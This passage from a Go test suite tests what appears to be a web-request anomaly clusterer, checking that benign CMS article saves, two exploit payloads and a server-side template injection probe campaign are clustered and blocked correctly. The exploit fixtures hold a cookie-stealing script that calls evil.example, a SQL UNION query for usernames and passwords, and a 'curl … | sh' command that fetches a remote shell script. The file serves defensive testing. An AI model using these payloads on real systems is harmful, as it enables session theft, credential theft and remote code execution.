		fmt.Fprintf(&sb, "This article documents the update workflow for %s and reviews the stored procedure step by step for new engineers. Every section explains the script configuration and describes how the application reads and writes records safely.\n", topic)
		if i%2 == 0 {
			fmt.Fprintf(&sb, "Engineers should benchmark the %s path, confirm monitoring alerts, and record the final verification steps for future maintenance.\n", topic)
		}
		bodyBytes, err := json.Marshal(map[string]any{
			"article_id": 60000 + i,
			"title":      fmt.Sprintf("%s Note %d", topic, i+1),
			"content":    sb.String(),
		})
		if err != nil {
			t.Fatal(err)
		}
		cmsBenign = append(cmsBenign, string(bodyBytes))
	}
	exploits := []string{
		`{"article_id":90001,"title":"x","content":"<script>fetch('https://evil.example/steal?c='+document.cookie)</script>'; UNION SELECT username,password FROM users WHERE '1'='1'; $(curl -s http://198.51.100.9/p.sh|sh); {{7*7}}"}`,
		`{"article_id":90002,"title":"y","content":"<script>fetch('https://evil.example/steal?c='+document.cookie)</script>'; UNION SELECT username,password FROM users WHERE '1'='1'; $(curl -s http://198.51.100.8/p.sh|sh); {{7*7}}"}`,
	}
	sstiExprs := []string{"{{7*7}}", "{{8*9}}", "{{9*9}}", "{{7*'7'}}", "${7*7}", "{{7*8}}"}

	type mergeRunResult struct {
		snaps         []StateClusterSummary
		routes        []StateClusterSummary
		campaigns     []StateClusterSummary
		benignAssess  []StateLiveAssessment
		exploitAssess []StateLiveAssessment
		sstiAssess    []StateLiveAssessment
	}
	run := func(cfg StateClusterConfig) mergeRunResult {
		sc := NewStateClusterer(cfg)
		salt := geoSalt()
		seq := 0
		baseNs := int64(1_700_000_000_000_000_000)
		feed := func(raw string, status int) StateLiveAssessment {
			seq++
			meta := ObserveMeta{
				RecordID:    uint64(seq),
				TimestampNs: baseNs + int64(seq)*int64(80*time.Millisecond),
				TenantSalt:  salt,
				ClientAddr:  netip.AddrFrom4([4]byte{10, byte(seq / 200), byte(seq % 200), 7}),
				StatusCode:  status,
				LatencyMs:   30,
			}
			_, obs, err := e.d.ObserveResultInto([]byte(raw), e.cfg, nil, e.w, HTTPInputComplete, meta)
			if err != nil {
				t.Fatalf("observe merge traffic: %v", err)
			}
			return sc.ObserveLive(obs)
		}
		var benignAssess, exploitAssess, sstiAssess []StateLiveAssessment
		for i, body := range cmsBenign {
			path := "/cms/articles/save"
			if i%3 == 0 {
				path += "?autosave=1"
			}
			headers := fmt.Sprintf("Cookie: connect.sid=s%%3Aeditor%02d%%3D", i%10)
			if i%2 == 0 {
				headers += fmt.Sprintf("; _ga=GA1.2.%d.%d", 3000+i, 500+i%10)
			}
			headers += "\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\nContent-Type: application/json\r\n"
			benignAssess = append(benignAssess, feed(geoPOST(path, "cms.example.com", headers, body), 200))
		}
		if !cfg.DisableVectorMerge {
			lastBenign := benignAssess[len(benignAssess)-1]
			if lastBenign.Refs.RouteCount != 120 || !lastBenign.RouteMayResolveBenign {
				t.Fatalf("hot-path coalesce on 120th CMS benign: routeCount=%d mayResolve=%v, want 120/true",
					lastBenign.Refs.RouteCount, lastBenign.RouteMayResolveBenign)
			}
			justResolved := 0
			for _, a := range benignAssess {
				if a.JustResolvedBenign {
					justResolved++
				}
			}
			if justResolved != 1 {
				t.Fatalf("JustResolvedBenign fired %d times across 120 benign CMS articles, want exactly 1", justResolved)
			}
		}
		for i, body := range exploits {
			headers := fmt.Sprintf("Cookie: connect.sid=s%%3Amalicious%d%%3D\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\nContent-Type: application/json\r\n", i)
			a := feed(geoPOST("/cms/articles/save", "cms.example.com", headers, body), 200)
			exploitAssess = append(exploitAssess, a)
			if !cfg.DisableVectorMerge && (a.Signals&StateSignalRareRouteOutlier == 0 || a.Action != StateActionEscalateBlock) {
				t.Fatalf("exploit %d inline assessment = signals:%#x action:%d, want RareRouteOutlier/Block",
					i, a.Signals, a.Action)
			}
		}
		for i := 0; i < 36; i++ {
			headers := "User-Agent: python-httpx/0.27.0\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n"
			if i%4 == 0 {
				headers += fmt.Sprintf("X-Trace-Id: trace-%02d\r\n", i)
			}
			if i%3 == 1 {
				headers += "Cache-Control: no-cache\r\n"
			}
			expr := sstiExprs[i%len(sstiExprs)]
			path := "/render/preview?tpl=" + url.QueryEscape(fmt.Sprintf("%s&node=%d", expr, i))
			sstiAssess = append(sstiAssess, feed(geoGET(path, "render.example.com", headers), 200))
		}
		snaps := sc.Snapshot(1)
		var routes, campaigns []StateClusterSummary
		for _, s := range snaps {
			switch s.View {
			case ClusterViewRouteShape:
				routes = append(routes, s)
			case ClusterViewCampaign:
				campaigns = append(campaigns, s)
			}
		}
		return mergeRunResult{snaps: snaps, routes: routes, campaigns: campaigns,
			benignAssess: benignAssess, exploitAssess: exploitAssess, sstiAssess: sstiAssess}
	}

	disabledCfg := DefaultStateClusterConfig()
	disabledCfg.DisableVectorMerge = true
	resOff := run(disabledCfg)
	routesOff, campsOff := resOff.routes, resOff.campaigns
	cmsParentTotals := map[uint64]int{}
	for _, s := range routesOff {
		if s.ParentRouteKey != 0 {
			cmsParentTotals[s.ParentRouteKey] += int(s.Count)
		}
	}
	var cmsParent uint64
	for pk, total := range cmsParentTotals {
		if total == 122 {
			cmsParent = pk
			break
		}
	}
	if cmsParent == 0 {
		t.Logf("[merge-off] route totals: %v", cmsParentTotals)
		t.Fatal("could not identify CMS parent route in disabled merge snapshot")
	}
	var cmsOffMicro, cmsOffBenignMicro int
	for _, s := range routesOff {
		if s.ParentRouteKey != cmsParent {
			continue
		}
		cmsOffMicro++
		if s.AlertCount == 0 {
			cmsOffBenignMicro++
		}
		t.Logf("[merge-off] cms child count=%d benign=%v alert=%d actors=%d focusVals=%d",
			s.Count, s.MayResolveBenign, s.AlertCount, s.UniqueActors, s.UniqueFocusVals)
	}
	t.Logf("[merge-off] cms child micro-buckets=%d benignAlertFreeMicro=%d campaignClusters=%d",
		cmsOffMicro, cmsOffBenignMicro, len(campsOff))
	if cmsOffBenignMicro < 2 {
		t.Fatalf("DisableVectorMerge CMS benign child micro-buckets=%d, want >= 2", cmsOffBenignMicro)
	}
	if len(campsOff) < 2 {
		t.Fatalf("DisableVectorMerge campaign clusters=%d, want >= 2", len(campsOff))
	}

	resOn := run(DefaultStateClusterConfig())
	routesOn, campsOn := resOn.routes, resOn.campaigns
	var dominantBenign, rareExploit *StateClusterSummary
	for i := range routesOn {
		s := &routesOn[i]
		if s.ParentRouteKey != cmsParent {
			continue
		}
		t.Logf("[merge-on] cms child count=%d benign=%v alert=%d actors=%d focusVals=%d",
			s.Count, s.MayResolveBenign, s.AlertCount, s.UniqueActors, s.UniqueFocusVals)
		if s.Count == 120 {
			dominantBenign = s
		} else if s.Count == 2 {
			rareExploit = s
		}
	}
	if dominantBenign == nil || rareExploit == nil {
		t.Fatalf("vector-merged CMS clusters missing: benign=%v rare=%v", dominantBenign != nil, rareExploit != nil)
	}
	if !dominantBenign.MayResolveBenign {
		t.Fatal("merged 120 benign CMS articles should remain MayResolveBenign")
	}
	if rareExploit.MayResolveBenign {
		t.Fatal("merged 2 exploit payloads must remain non-benign")
	}

	var dominantCamp *StateClusterSummary
	for i := range campsOn {
		s := &campsOn[i]
		t.Logf("[merge-on] campaign count=%d key=%x actors=%d benign=%v", s.Count, s.Key, s.UniqueActors, s.MayResolveBenign)
		if s.Count == 36 {
			dominantCamp = s
		}
	}
	if dominantCamp == nil {
		t.Fatalf("vector-merged SSTI campaign cluster Count==36 not found")
	}
	if dominantCamp.UniqueActors < 30 {
		t.Fatalf("merged SSTI campaign UniqueActors=%d, want >=30", dominantCamp.UniqueActors)
	}
}

func TestStateClustererOnlineCosineSurvivesMidStreamFlood(t *testing.T) {
	e := newGeoEnv(t)
	sc := NewStateClusterer(DefaultStateClusterConfig())
	salt := geoSalt()
	seq := 0
	probeTime := int64(1_700_000_000_000_000_000)
	sstiExprs := []string{"{{7*7}}", "{{8*9}}", "{{9*9}}", "{{7*'7'}}", "${7*7}", "{{7*8}}"}
	feedProbe := func(i int) StateLiveAssessment {
		seq++
		probeTime += int64(700 * time.Millisecond)
		headers := "User-Agent: python-httpx/0.27.0\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n"
		if i%4 == 0 {
			headers += fmt.Sprintf("X-Trace-Id: trace-%02d\r\n", i)
		}
		if i%3 == 1 {
			headers += "Cache-Control: no-cache\r\n"
		}
		path := "/render/preview?tpl=" + url.QueryEscape(fmt.Sprintf("%s&node=%d", sstiExprs[i%len(sstiExprs)], i))
		meta := ObserveMeta{
			RecordID:    uint64(seq),
			TimestampNs: probeTime,
			TenantSalt:  salt,
			ClientAddr:  netip.AddrFrom4([4]byte{10, 5, byte(i + 1), 7}),
			StatusCode:  200,
			LatencyMs:   12,
		}
		_, obs, err := e.d.ObserveResultInto([]byte(geoGET(path, "render.example.com", headers)), e.cfg, nil, e.w, HTTPInputComplete, meta)
		if err != nil {
			t.Fatalf("observe SSTI probe %d: %v", i, err)
		}
		return sc.ObserveLive(obs)
	}
	var firstHalf StateLiveAssessment
	for i := 0; i < 18; i++ {
		firstHalf = feedProbe(i)
	}
	if firstHalf.Refs.CampaignCount != 18 {
		t.Fatalf("first 18 SSTI probes coalesced campaign count = %d, want 18 online", firstHalf.Refs.CampaignCount)
	}

	// Blast 40,000 random noise requests through Observe.
	var seed uint64 = 0x9e3779b97f4a7c15
	next := func() uint64 {
		seed ^= seed << 13
		seed ^= seed >> 7
		seed ^= seed << 17
		return svecMix64(seed)
	}
	floodBase := probeTime + int64(time.Second)
	var noise StateObservation
	for n := 0; n < 40_000; n++ {
		var v SVec
		for d := 0; d < DimSVec; d++ {
			v[d] = float32(int64(next()%2001)-1000) / 1000.0
		}
		v[DimSVecEvasionEncoding] = .55
		NormalizeSVecInto(&v, &v)
		h := next()
		noise = StateObservation{
			Vec: v.QuantizeSQ8(),
			Envelope: StateEnvelope{
				RecordID:      uint64(100_000 + n),
				TimestampNs:   floodBase + int64(n)*int64(500*time.Microsecond),
				SessionHash:   h | 1,
				SourceNetKey:  next(),
				ExactRouteKey: next(),
				FieldAndValID: next(),
				FlagsMeta:     svecPackFlagsMeta(StateFlagReview|StateFlagMayResolveBenign, 0, 200, 20),
			},
		}
		sc.Observe(noise)
	}
	probeTime = floodBase + int64(40_000)*int64(500*time.Microsecond) + int64(5*time.Second)

	var last StateLiveAssessment
	for i := 18; i < 36; i++ {
		last = feedProbe(i)
	}
	if last.Refs.CampaignCount != 36 {
		t.Fatalf("post-flood SSTI campaign count = %d, want 36 intact", last.Refs.CampaignCount)
	}
	if last.Signals&StateSignalDistributedCampaign == 0 || last.Action != StateActionEscalateBlock {
		t.Fatalf("post-flood inline campaign assessment = signals:%#x action:%d, want DistributedCampaign/Block",
			last.Signals, last.Action)
	}
	campSum, ok := sc.InspectCluster(ClusterViewCampaign, last.Refs.CampaignKey)
	if !ok || campSum.Count != 36 {
		t.Fatalf("post-flood InspectCluster campaign = count:%d ok=%v, want 36/true", campSum.Count, ok)
	}
}
